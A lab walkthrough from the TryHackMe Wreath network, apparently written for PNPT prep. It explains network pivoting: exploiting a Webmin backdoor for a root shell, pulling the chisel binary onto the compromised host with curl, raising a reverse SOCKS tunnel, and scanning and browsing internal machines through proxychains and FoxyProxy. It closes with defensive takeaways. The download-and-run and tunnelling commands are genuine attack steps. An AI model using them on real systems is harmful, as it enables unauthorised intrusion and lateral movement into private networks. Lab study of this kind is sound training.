# Pivoting Through a Compromised Host: A Reverse SOCKS Tunnel with chisel

> A hands-on walkthrough of pivoting from a single owned web server into a hidden internal network — building a reverse SOCKS tunnel with chisel, driving tools through it with proxychains, and reaching an internal web app in the browser with FoxyProxy. Based on the TryHackMe *Wreath* network.

**By Red** · PNPT prep · generic methodology only, no real exam content (NDA).

---

## The problem: a network with no door

You rarely reach the crown jewels directly. In a real engagement — and in Wreath — only one machine faces the outside world. The real targets sit on an internal network with **no route** from your attacking box.

```
You (Kali)  →  prod-serv (10.200.180.200)  →  git-serv (10.200.180.150)  →  personal-PC (10.200.180.100)
  reachable       internet-facing                hidden                        hidden
```

`prod-serv` is **dual-homed** — it has one foot on the internet and one foot on the internal network. Own it, and it becomes your **bridge**. Pivoting is a **routing** problem, not a stealth trick: you tunnel through the bridge because it is the *only path*.

## The foothold (in brief)

`prod-serv` runs a backdoored **Webmin 1.890** (CVE-2019-15107) on port 10000 — an unauthenticated command-injection that runs as root. A quick two-stage scan finds it:

```bash
nmap -p- --min-rate 10000 10.200.180.200          # stage 1: all ports
nmap -sV -p 22,80,443,10000 10.200.180.200         # stage 2: versions → MiniServ 1.890
```

From there, `exploit/linux/http/webmin_backdoor` (with `SSL true` and `LHOST` set to the **tun0** VPN interface) lands a root shell. Webmin runs as root, so no privilege escalation is needed.

> **Lesson — LHOST is your tunnel IP.** On a multi-homed attack box, the reverse shell must call back to your `tun0` address (the one on the target's network), never the internet-facing interface. Getting this wrong produces "exploit completed, but no session created" every time.

## Why chisel

chisel builds a SOCKS proxy **over HTTP**, and crucially needs **no SSH access** to the pivot — perfect when all you have is a web shell. The client dials *back out* to you, which sails through the firewall (outbound is allowed, inbound is blocked — exactly like a reverse shell).

### Step 1 — get chisel onto the pivot

The same Linux binary runs on both ends. Serve it from Kali, pull it on prod-serv:

```bash
# On Kali, in the folder that holds chisel:
cd /usr/local/bin
python3 -m http.server 80
```

```bash
# On prod-serv (via the web shell):
curl http://10.250.180.10/chisel -o /tmp/chisel
chmod +x /tmp/chisel
```

> **Lesson — don't assume your tools exist on the target.** prod-serv is CentOS, which ships `curl` but not always `wget`. A dumb shell hides "command not found," so four silent `wget` failures looked like nothing happening. The tell: the HTTP server logged no `GET`. `curl` worked on the first try.

### Step 2 — raise the tunnel

```bash
# On Kali — the server (the anchor):
chisel server -p 9999 --reverse
```

```bash
# On prod-serv — the client (dials back, opens the proxy):
/tmp/chisel client 10.250.180.10:9999 R:socks
```

The server log confirms it:

```
session#1: Open (addr=10.200.180.200 remotes=R:127.0.0.1:1080:socks)
proxy#R:127.0.0.1:1080=>socks: Listening
```

A SOCKS proxy is now listening on **your Kali at 127.0.0.1:1080**, tunnelled through prod-serv into the hidden network. The client "hangs" — that is correct; it is holding the tunnel open.

> **Lesson — only the client runs on the target.** The server, the proxy, proxychains and every tool stay on Kali. The proxy IP is `127.0.0.1` because the server (which opened it) runs on Kali — not the target, not tun0. Mixing up which machine runs what is the single biggest trap in pivoting; `hostname` is the "where am I?" button.

## Driving tools through the pipe

Point proxychains at the proxy, then prefix any tool:

```bash
# /etc/proxychains.conf  (bottom line):
#   socks5  127.0.0.1  1080

proxychains nmap -sT -Pn -p 80,445,3389,5985 10.200.180.150
```

> **Lesson — two mandatory flags through a SOCKS proxy.** `-sT` (a SOCKS proxy only carries complete TCP connections, never the raw SYN of the default `-sS`) and `-Pn` (ICMP can't cross SOCKS, so without it nmap marks the host "down"). Keep the port list short — every port is a full tunnelled connection.

Scanning `git-serv` through the tunnel reveals **80 (http), 3389 (RDP), 5985 (WinRM)** — a machine Kali could not touch moments earlier.

## Reaching the web app in the browser

Command-line tools use proxychains; the **browser** uses **FoxyProxy**. Add a proxy in Firefox:

- Type: **SOCKS5** · Host: `127.0.0.1` · Port: `1080` · (Proxy DNS on)

Enable it, then browse to `http://10.200.180.150/`. Up comes git-serv's web service — a **GitStack** login page — served from a machine with no route to the internet, rendered in your browser through the tunnel.

(A Django debug page even leaked the URL routes, including `^gitstack/` — a real `DEBUG = True` misconfiguration you would flag in a report.)

## Troubleshooting note: "everything is filtered"

Mid-way, every port on *every* host came back `filtered`. The instinct is to blame the target firewall — but when **all hosts and all ports** go dark at once, suspect **your own connection**. A check showed `tun0` was missing from `ip a`: the VPN had dropped. Restarting the room brought it back.

> **Lesson — all-filtered everywhere = check your route, not their firewall.** One firewalled host is normal; the whole network going silent is a you-side problem.

## What this buys an attacker — and how to stop it

With the tunnel up, git-serv's GitStack is the next foothold, and git-serv in turn becomes the pivot to the final workstation. Every machine you own becomes the launchpad for the next.

**Defensive takeaways:**
- Patch internet-facing services promptly (the Webmin 1.890 backdoor was a known CVE).
- Segment internal networks and restrict which hosts a DMZ server can reach — a dual-homed web server should not have broad access to the internal subnet.
- Turn off framework debug mode in production (no leaked routes/stack traces).
- Monitor for unexpected outbound connections from server hosts (a chisel client dialling out is anomalous).

---

*Built by **Red** as part of my PNPT prep · built with AI assistance for formatting · Licensed CC BY-NC 4.0 — free to use and share with credit, not for sale · No real exam content (NDA) · Generic methodology only.*
